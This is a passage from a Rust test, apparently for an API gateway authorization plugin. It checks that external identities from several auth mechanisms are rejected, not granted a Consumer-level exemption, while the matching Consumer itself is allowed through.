    for mechanism in [
        "jwks_auth",
        "ldap_auth",
        "oauth2_introspection",
        "oidc_relying_party",
        "soap_ws_security",
    ] {
        let mut external =
            super::plugin_utils::committed_external_identity_context("security-scanner", mechanism);
        external.set_raw_query_string("q=needle".into());
        assert!(
            matches!(
                plugin.authorize(&mut external).await,
                PluginResult::Reject { .. }
            ),
            "{mechanism}: an external identity must not inherit a Consumer exemption"
        );
    }

    let mut scanner = super::plugin_utils::consumer_context("security-scanner");
    scanner.set_raw_query_string("q=needle".into());
    assert!(matches!(
        plugin.authorize(&mut scanner).await,
        PluginResult::Continue
    ));
}
